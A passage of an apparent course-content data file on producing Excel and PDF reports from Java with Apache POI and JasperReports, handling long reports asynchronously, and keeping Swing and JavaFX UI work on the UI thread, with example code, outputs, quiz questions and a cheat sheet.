      p: ['A report that takes 40 seconds breaks timeouts, blocks a connection to the database, and is ordered three more times by an impatient user. Better: `POST /reports` answers with **202** and an address; a job creates the file, stores it in the object storage, and the user gets a link that expires.',
          'Small files may go straight into the response, with `StreamingResponseBody` and the headers `Content-Type` and `Content-Disposition: attachment; filename="orders.xlsx"`. Clean the file name when it contains input. And limit how many reports run at the same time: two or three workers, as each one takes a lot of memory.'],
      c: ['key', 'Over 2 seconds: job + link instead of a waiting browser.'], on: ['data', 'excel', 'report'], o: { mem: { l: 'REPORT', c: ['202 Accepted', 'job: running', 'job: done', 'link, 15 min'], hl: [0] } }, note: 'POST /reports → 202, Location: /reports/42', m: ['40 seconds?', 'asynchronous', 'raising the timeout'] },
    { tag: 'THEORY', n: 'UI thread', h: 'Desktop: a single thread draws',
      p: ['Swing, JavaFX, Android, the browser: every interface has **one** thread that processes events and draws. In Swing it is the **Event Dispatch Thread** (EDT), in JavaFX the *JavaFX Application Thread*. Two rules follow: interface components may be touched **only** there, and nothing long may run there.',
          'If you load a report in a button’s listener for 10 seconds, the window freezes and turns white. So: `SwingWorker` calculates in the background (`doInBackground`) and delivers the result to the EDT (`done`). From other threads you use `SwingUtilities.invokeLater`, in JavaFX `Platform.runLater` or a `Task`. You know this from the previous lesson: it is an event loop.'],
      c: ['key', 'UI thread: touch the UI only there, and never block it.'], on: ['ui'], o: { mem: { l: 'WHO DOES WHAT?', c: ['EDT: click', 'worker: load 10 s', 'EDT: fill the table'], hl: [1] } }, note: 'doInBackground() → worker thread      done() → EDT', m: ['window frozen?', 'work in the EDT', 'UI from any thread'] },
    { tag: 'TRADE-OFF', n: 'Swing or JavaFX', h: 'Swing, JavaFX or the web?',
      p: ['**Swing** has been part of the JDK since 1998, is no longer developed much but is maintained. IntelliJ IDEA is built with it. With the look and feel **FlatLaf** it looks modern. **JavaFX** is separate from the JDK since 11 (OpenJFX): properties with binding, CSS, FXML, charts. A new version comes every half year, matching the JDK.',
          'For a new internal tool the web is usually the standard, because nothing has to be distributed. Desktop remains for devices, offline work, very fast input by keyboard, and many windows. Distribution is by **jpackage**: it makes an installer with its own runtime for Windows, macOS and Linux; nobody has to install Java. Java Web Start and applets are gone; whoever still depends on them has to move.'],
      table: [['', 'Swing', 'JavaFX'], ['part of the JDK', 'yes', 'no (OpenJFX)'], ['design', 'look and feel, FlatLaf', 'CSS, FXML'], ['data', 'models (TableModel)', 'properties, binding'], ['background', 'SwingWorker', 'Task, Service'], ['UI thread', 'invokeLater', 'Platform.runLater']],
      c: ['tip', 'jpackage delivers the runtime with it: no more “which Java is installed?”'], on: ['ui'], v: 'JDK 16+: jpackage', note: 'jpackage --input lib --main-jar tool.jar --type msi', m: ['which toolkit?', 'existing: stay', 'applets'] },
    { tag: 'CASE', n: 'Legacy Swing', h: 'Case: taking over a Swing application',
      p: ['You inherit 80,000 lines. The class `MainFrame` has 6,000 of them: SQL in the listeners, `Thread.sleep` in between, changes to tables from any thread. Sometimes a row disappears, and nobody knows why. A rewrite was estimated at two years.',
          'A way in steps: first make it run on a current JDK and distribute it with jpackage. Then switch on a check that reports UI access outside of the EDT, and correct these places: the sporadic errors go away. Then take SQL and rules out of the listeners into classes that can be tested without a window. This core can later sit behind a REST interface, and one screen after another moves to the web. After each step it works, and each step is useful by itself.'],
      c: ['key', 'First get the logic out of the listeners. Then the interface is exchangeable.'], on: ['ui', 'data'], note: 'actionPerformed → service.approve(id) → repository', m: ['where to begin?', 'logic out of the UI', 'two years of rewriting'] },
    { tag: 'RECAP', n: 'Summary', h: 'Knowing which tool, and one trap for each',
      p: ['In an interview these topics come mostly as experience questions: “Have you produced Excel or PDF from Java?” A good short answer names the tool, the size of the data and one trap you know: SXSSF for large files, fonts in the container, formulas from customers in a CSV.',
          'For desktop, one sentence is enough: “The interface has a single thread. Long work goes to a SwingWorker or Task.” With this you have understood the most frequent error in all desktop applications.'],
      table: [['Task', 'Remember'], ['small Excel', 'XSSF, types, styles once'], ['large Excel', 'SXSSF + fetchSize'], ['Excel import', 'DataFormatter, all errors with row'], ['CSV', 'neutralise = + - @'], ['PDF', 'template, own fonts, compile once'], ['over 2 seconds', '202 + job + link'], ['desktop', 'UI thread; SwingWorker / Task'], ['distribution', 'jpackage']],
      c: ['key', 'Right tool, real types, own fonts, free UI thread.'], on: ['data', 'excel', 'report', 'ui'], note: 'the recipient opens it in Excel, not in the test', m: ['short form?', 'types, fonts, UI thread', 'only the happy case'] },
  ],
  code: { title: 'JAVA', name: 'ExcelExport.java', lib: 'Apache POI', src: `import java.io.*;
import java.time.LocalDate;
import java.util.*;
import org.apache.poi.ss.usermodel.*;
import org.apache.poi.ss.util.CellRangeAddress;
import org.apache.poi.xssf.streaming.SXSSFWorkbook;
import org.apache.poi.xssf.usermodel.XSSFWorkbook;

public class ExcelExport {
    record Line(String item, int qty, double price, LocalDate day) { }

    static byte[] write(List<Line> lines) throws IOException {
        try (Workbook wb = new XSSFWorkbook(); ByteArrayOutputStream out = new ByteArrayOutputStream()) {
            Sheet sheet = wb.createSheet("Orders");
            CellStyle money = wb.createCellStyle(), date = wb.createCellStyle();          // once per workbook
            money.setDataFormat(wb.createDataFormat().getFormat("0.00"));
            date.setDataFormat(wb.createDataFormat().getFormat("dd/mm/yyyy"));
            Row head = sheet.createRow(0);
            for (String h : List.of("Item", "Qty", "Price", "Day", "Total")) head.createCell(Math.max(0, head.getLastCellNum())).setCellValue(h);
            int r = 1;
            for (Line l : lines) {
                Row row = sheet.createRow(r++);
                row.createCell(0).setCellValue(l.item());
                row.createCell(1).setCellValue(l.qty());                                  // number, not text
                row.createCell(2).setCellValue(l.price()); row.getCell(2).setCellStyle(money);
                row.createCell(3).setCellValue(l.day());   row.getCell(3).setCellStyle(date);
                row.createCell(4).setCellFormula("B" + r + "*C" + r); row.getCell(4).setCellStyle(money);
            }
            Cell sum = sheet.createRow(r).createCell(4);
            sum.setCellFormula("SUM(E2:E" + r + ")"); sum.setCellStyle(money);
            sheet.createFreezePane(0, 1);
            sheet.setAutoFilter(new CellRangeAddress(0, r - 1, 0, 4));
            wb.getCreationHelper().createFormulaEvaluator().evaluateAll();                // or readers see 0
            wb.write(out);
            return out.toByteArray();
        }
    }

    public static void main(String[] args) throws IOException {
        byte[] file = write(List.of(new Line("Pen", 3, 1.5, LocalDate.of(2026, 12, 28)), new Line("=1+1", 1, 20, LocalDate.of(2027, 1, 4))));
        System.out.println("a ZIP: " + (char) file[0] + (char) file[1]);

        try (Workbook wb = WorkbookFactory.create(new ByteArrayInputStream(file))) {
            DataFormatter seen = new DataFormatter(Locale.UK);
            seen.setUseCachedValuesForFormulaCells(true);
            for (Row row : wb.getSheetAt(0)) {
                StringJoiner line = new StringJoiner(" | ");
                for (Cell c : row) line.add(seen.formatCellValue(c));
                System.out.println(line);
            }
            Row first = wb.getSheetAt(0).getRow(1);
            System.out.println("date is stored as " + first.getCell(3).getNumericCellValue());
            System.out.println("customer text: " + wb.getSheetAt(0).getRow(2).getCell(0).getCellType() + ", missing cell: " + first.getCell(9));
        }

        try (SXSSFWorkbook big = new SXSSFWorkbook(100)) {                                // window of 100 rows
            Sheet s = big.createSheet();
            for (int i = 0; i < 1000; i++) s.createRow(i).createCell(0).setCellValue(i);
            System.out.println("row 0 in memory: " + (s.getRow(0) != null) + ", row 999: " + (s.getRow(999) != null));
        }
    }
}`, out: `a ZIP: PK
Item | Qty | Price | Day | Total
Pen | 3 | 1.50 | 28/12/2026 | 4.50
=1+1 | 1 | 20.00 | 04/01/2027 | 20.00
24.50
date is stored as 46384.0
customer text: STRING, missing cell: null
row 0 in memory: false, row 999: true` },
  codes: [
    { title: 'JAVA', name: 'InvoicePdf.java', lib: 'JasperReports 7', src: `import java.io.*;
import java.util.*;
import net.sf.jasperreports.engine.*;
import net.sf.jasperreports.engine.data.JRBeanCollectionDataSource;
import net.sf.jasperreports.engine.export.JRCsvExporter;
import net.sf.jasperreports.export.*;

public class InvoicePdf {
    public static class Line {                                             // JavaBean: public, with getters
        private final String item; private final int qty; private final double price;
        public Line(String item, int qty, double price) { this.item = item; this.qty = qty; this.price = price; }
        public String getItem() { return item; }
        public int getQty() { return qty; }
        public double getPrice() { return price; }
    }

    static final String TEMPLATE = """
        <jasperReport name="invoice" language="java" pageWidth="300" pageHeight="400" columnWidth="260"
                      leftMargin="20" rightMargin="20" topMargin="20" bottomMargin="20">
          <parameter name="CUSTOMER" class="java.lang.String"/>
          <field name="item" class="java.lang.String"/>
          <field name="qty" class="java.lang.Integer"/>
          <field name="price" class="java.lang.Double"/>
          <variable name="SUM" class="java.lang.Double" calculation="Sum">
            <expression><![CDATA[$F{qty} * $F{price}]]></expression>
          </variable>
          <title height="20"><element kind="textField" x="0" y="0" width="260" height="20">
            <expression><![CDATA["Invoice for " + $P{CUSTOMER}]]></expression></element></title>
          <detail><band height="20"><element kind="textField" x="0" y="0" width="160" height="20">
            <expression><![CDATA[$F{qty} + " x " + $F{item}]]></expression></element></band></detail>
          <summary height="20"><element kind="textField" x="0" y="0" width="260" height="20">
            <expression><![CDATA["Total " + $V{SUM}]]></expression></element></summary>
        </jasperReport>""";

    public static void main(String[] args) throws Exception {
        JasperReport compiled = JasperCompileManager.compileReport(new ByteArrayInputStream(TEMPLATE.getBytes("UTF-8")));   // once

        for (int rows : new int[] {2, 40}) {
            List<Line> lines = new ArrayList<>();
            for (int i = 1; i <= rows; i++) lines.add(new Line("Item " + i, i, 1.5));
            JasperPrint print = JasperFillManager.fillReport(compiled, new HashMap<>(Map.of("CUSTOMER", "Ana")), new JRBeanCollectionDataSource(lines));
            byte[] pdf = JasperExportManager.exportReportToPdf(print);
            System.out.println(new String(pdf, 0, 5) + " pages: " + print.getPages().size());
            if (rows == 2) {
                StringWriter text = new StringWriter();
                JRCsvExporter csv = new JRCsvExporter();                    // the same pages as text: easy to test
                csv.setExporterInput(new SimpleExporterInput(print));
                csv.setExporterOutput(new SimpleWriterExporterOutput(text));
                csv.exportReport();
                System.out.println(text.toString().strip());
            }
        }
    }
}`, out: `%PDF- pages: 1
Invoice for Ana
1 x Item 1
2 x Item 2
Total 4.5
%PDF- pages: 3` },
    { title: 'JAVA', name: 'UiThread.java', local: 'needs the desktop module and threads', src: `import java.awt.*;
import java.util.concurrent.CountDownLatch;
import javax.swing.*;
import javax.swing.table.DefaultTableModel;

public class UiThread {
    public static void main(String[] args) throws Exception {
        System.setProperty("java.awt.headless", "true");                    // no screen: as in a container
        DefaultTableModel table = new DefaultTableModel(new String[] {"Item"}, 0);
        table.addTableModelListener(e -> System.out.println("table changed on the EDT: " + SwingUtilities.isEventDispatchThread()));
        CountDownLatch finished = new CountDownLatch(1);

        SwingUtilities.invokeAndWait(() -> new SwingWorker<String, Void>() {  // as if in a button listener
            @Override protected String doInBackground() throws Exception {
                System.out.println("loading on the EDT: " + SwingUtilities.isEventDispatchThread());
                Thread.sleep(50);                                            // slow query: the window stays alive
                return "Pen";
            }
            @Override protected void done() {
                try { table.addRow(new Object[] {get()}); }                  // get() also delivers the exception
                catch (Exception e) { System.out.println("show the error: " + e.getCause()); }
                finished.countDown();
            }
        }.execute());
        finished.await();

        try { new JFrame("Orders"); } catch (HeadlessException e) { System.out.println("no screen: HeadlessException"); }
        System.exit(0);
    }
}`, out: `loading on the EDT: false
table changed on the EDT: true
no screen: HeadlessException` },
  ],
  quiz: [
    ['Exporting 500,000 rows to .xlsx ends in an OutOfMemoryError. What helps?', ['XSSFWorkbook with more styles', 'SXSSFWorkbook, plus streaming from the database', 'autoSizeColumn', 'HSSFWorkbook'], 1, 'Only a window of rows stays in memory.'],
    ['Why does a PDF in the container look different from that on the laptop?', ['PDF is random', 'Java draws differently on Linux', 'Fonts are missing in the slim image', 'The clock'], 2, 'Bring the fonts with you and embed them.'],
    ['A Swing window freezes while loading. The reason?', ['Work is done in the Event Dispatch Thread', 'Too few cores', 'Swing is outdated', 'Missing repaint()'], 0, 'Use a SwingWorker.'],
  ],
  cheat: ['POI: XSSF small, SXSSF large, event model for reading large files.', 'Types not text; date = number + format; styles once per workbook.', 'Formulas: evaluateAll, or other readers see 0.', 'Import: DataFormatter, null cells, all errors with row and column.', 'CSV: neutralise text starting with = + - @.', 'Jasper: compile once → fill → export; $F, $P, $V; bring fonts.', 'Long reports: 202, job, link; few at a time.', 'Desktop: UI only in the UI thread; SwingWorker / Task; jpackage.'],
}),
};
